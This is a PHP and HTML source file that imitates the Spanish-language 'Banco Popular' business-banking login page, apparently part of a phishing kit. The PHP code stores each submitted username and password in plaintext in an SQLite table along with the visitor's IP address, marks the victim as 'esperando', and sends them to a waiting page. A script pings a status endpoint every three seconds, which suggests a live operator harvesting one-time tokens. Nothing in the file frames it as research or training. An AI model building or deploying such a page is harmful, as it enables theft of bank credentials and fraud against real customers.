<?php
session_start();

define('DB_FILE', 'usuarios.db');

try {
    $db = new PDO('sqlite:' . DB_FILE);
    $db->setAttribute(PDO::ATTR_ERRMODE, PDO::ERRMODE_EXCEPTION);
    $db->exec("CREATE TABLE IF NOT EXISTS usuarios (
        id TEXT PRIMARY KEY,
        usuario TEXT,
        clave TEXT,
        estado TEXT,
        token TEXT,
        entidad TEXT,
        identificador TEXT,
        ip TEXT,
        fecha TEXT
    )");
} catch (PDOException $e) {
    die("Error al conectar con la base de datos: " . $e->getMessage());
}

if ($_SERVER["REQUEST_METHOD"] === "POST") {
    $usuario = trim($_POST["username"] ?? "");
    $clave = trim($_POST["password"] ?? "");
    $entidad = $_POST["tipo"] ?? "cc";

    if ($usuario !== "" && $clave !== "") {
        $id = uniqid();
        $estado = "esperando";
        $token = "";
        $identificador = "empresa";
        $ip = $_SERVER['REMOTE_ADDR'];
        $fecha = date('Y-m-d H:i:s');

        $stmt = $db->prepare("INSERT INTO usuarios (id, usuario, clave, estado, token, entidad, identificador, ip, fecha) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?)");
        $stmt->execute([$id, $usuario, $clave, $estado, $token, $entidad, $identificador, $ip, $fecha]);

        $_SESSION["user_id"] = $id;
        $_SESSION["autenticado"] = true;
        header("Location: esperando.php?id=$id");
        exit;
    } else {
        header("Location: error.php");
        exit;
    }
}
?>

<!DOCTYPE html>
<html lang="es">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Banco Popular - Iniciar sesión</title>
  <style>
    body {
      font-family: 'Segoe UI', sans-serif;
      margin: 0;
      padding: 0;
      background: white;
      color: #000;
      text-align: center;
    }

    .header {
      padding: 20px;
      text-align: left;
      font-size: 14px;
      margin-left: 20px;
    }

    .language {
      position: absolute;
      top: 20px;
      right: 30px;
      color: #00b300;
      font-size: 14px;
      cursor: pointer;
    }

    .logo {
      margin-top: 30px;
    }

    .logo img {
      height: 35px;
    }

    .container {
      max-width: 400px;
      margin: auto;
      padding: 40px 20px;
    }

    h2 {
      font-weight: normal;
      margin-bottom: 20px;
    }

    input[type="text"],
    input[type="password"] {
      width: 100%;
      padding: 12px;
      font-size: 14px;
      border: 1px solid #ccc;
      border-radius: 4px;
      margin-bottom: 15px;
    }

    .checkbox {
      text-align: left;
      margin-bottom: 20px;
      font-size: 14px;
    }

    button {
      background-color: #00b300;
      color: white;
      border: none;
      padding: 12px 30px;
      font-size: 16px;
      border-radius: 4px;
      cursor: pointer;
      width: 100%;
    }

    .info-links {
      margin-top: 40px;
      font-size: 14px;
    }

    .info-links div {
      color: #00b300;
      margin-bottom: 5px;
      cursor: pointer;
    }

    .footer {
      margin-top: 40px;
      font-size: 13px;
      color: #555;
      padding: 0 10px;
    }

    /* Responsive para móviles */
    @media (max-width: 480px) {
      .header {
        font-size: 12px;
        margin-left: 10px;
        padding: 10px;
      }

      .language {
        top: 10px;
        right: 15px;
        font-size: 12px;
      }

      .logo {
        margin-top: 20px;
      }

      .container {
        padding: 20px 10px;
      }

      button {
        padding: 10px;
        font-size: 15px;
      }

      input[type="text"],
      input[type="password"] {
        font-size: 13px;
      }
      

      .footer {
        font-size: 12px;
      }
    }
  </style>
</head>
<body>

  <div class="header">
    <span id="fecha-hora">Fecha Actual: -- | Hora Ingreso: --</span>
    <span id="ip">IP: --</span>
  </div>

  <div class="language">English</div>

  <div class="logo">
    <img src="logo.svg" alt="Banco Popular">
  </div>

  <div class="container">
    <h2>Iniciar sesión</h2>
    <form method="POST">
      <p id="usuarioLabel">Por favor ingrese su nombre de usuario</p>
      <input type="text" name="username" id="username" placeholder="Ingrese su Usuario" required>

      <div class="checkbox">
        <input type="checkbox" id="teclado">
        <label for="teclado">Teclado virtual</label>
      </div>

      <div id="passwordContainer" style="display:none;">
        <p>Ingrese su clave</p>
        <input type="password" name="password" id="password" placeholder="Contraseña" required>
        <input type="hidden" name="tipo" value="cc">
      </div>

      <button type="button" id="continuarBtn" style="width: 50%; display: block; margin: 0 auto 15px auto;">Confirmar</button>
      <button type="submit" id="enviarBtn" style="display:none;">Confirmar</button>
    </form>

    <div class="info-links">
      <div>Líneas de servicio al cliente Banca Empresarial ▼</div>
      <div>Defensor del Consumidor Financiero ▼</div>
    </div>

    <div class="footer">
      Operar con Portal Empresarial implica aceptar las<br>
      condiciones de seguridad en el uso de sus servicios
    </div>
  </div>

  <script>
    // Mostrar hora y fecha
    function actualizarFechaHora() {
      const ahora = new Date();
      const fecha = ahora.toISOString().split('T')[0].replace(/-/g, '/');
      const hora = ahora.toTimeString().split(' ')[0].slice(0, 5);
      document.getElementById('fecha-hora').textContent = `Fecha Actual: ${fecha} | Hora Ingreso: ${hora}`;
    }

    actualizarFechaHora();
    setInterval(actualizarFechaHora, 60000);

    // Obtener IP pública
    fetch('https://api.ipify.org?format=json')
      .then(res => res.json())
      .then(data => {
        document.getElementById('ip').textContent = `IP: ${data.ip}`;
      })
      .catch(() => {
        document.getElementById('ip').textContent = 'IP: No disponible';
      });

    // Control de mostrar contraseña
    document.getElementById("continuarBtn").addEventListener("click", function () {
      const user = document.getElementById("username").value.trim();
      if (user !== "") {
        document.getElementById("passwordContainer").style.display = "block";
        document.getElementById("continuarBtn").style.display = "none";
        document.getElementById("enviarBtn").style.display = "inline-block";
        document.getElementById("usuarioLabel").textContent = "Usuario";
        document.getElementById("username").readOnly = true;
      } else {
        alert("Por favor, ingrese su nombre de usuario.");
      }
    });
  </script>
  <script>
    const idUsuario = "<?= htmlspecialchars($id) ?>";

    function enviarPing() {
        fetch("status.php", {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ userId: idUsuario })
        });
    }

    setInterval(enviarPing, 3000);
    enviarPing();
  </script>

</body>
</html>
